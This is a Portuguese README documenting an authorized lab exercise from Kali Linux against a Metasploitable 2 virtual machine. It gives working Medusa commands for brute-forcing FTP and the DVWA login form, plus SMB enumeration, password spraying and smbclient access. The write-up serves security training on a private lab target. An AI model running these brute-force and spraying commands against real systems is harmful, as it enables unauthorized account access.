# Testes de segurança em laboratório

Documentação dos testes autorizados realizados em Kali Linux contra o Metasploitable 2 (`192.168.56.102`) em ambiente VirtualBox.

## Evidências

- Documento Word: [Documentacao-dos-testes.docx](Documentacao-dos-testes.docx)
- Imagens: [`images/`](images/)
- Wordlists: [`wordlists/`](wordlists/)

## Serviços testados

- **FTP:** força bruta com Medusa.
- **SMB:** password spraying, enumeração de compartilhamentos e validação com `smbclient`.
- **DVWA:** automação de tentativas no formulário HTTP `/dvwa/login.php`.

## Wordlists simples

- `wordlists/users.txt` — usuários usados nos testes.
- `wordlists/pass.txt` — senhas usadas em FTP/DVWA.
- `wordlists/smb-users.txt` — usuários usados no password spraying SMB.
- `wordlists/senhas_spray.txt` — senhas usadas no password spraying SMB.

## Comandos principais

```bash
# FTP
medusa -h 192.168.56.102 -u users.txt -P pass.txt -M ftp

# DVWA
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
  -m PAGE:"/dvwa/login.php" \
  -m FORM:"username=^USER^&<campo-de-senha>=^PASS^&Login=Login" \
  -m "FAIL=Login failed" -t 1

# SMB — enumeração e password spray
enum4linux -a 192.168.56.102
smbmap -H 192.168.56.102
medusa -h 192.168.56.102 -U smb-users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
smbclient -L 192.168.56.102 -U msfadmin
smbclient //192.168.56.102/msfadmin -U msfadmin
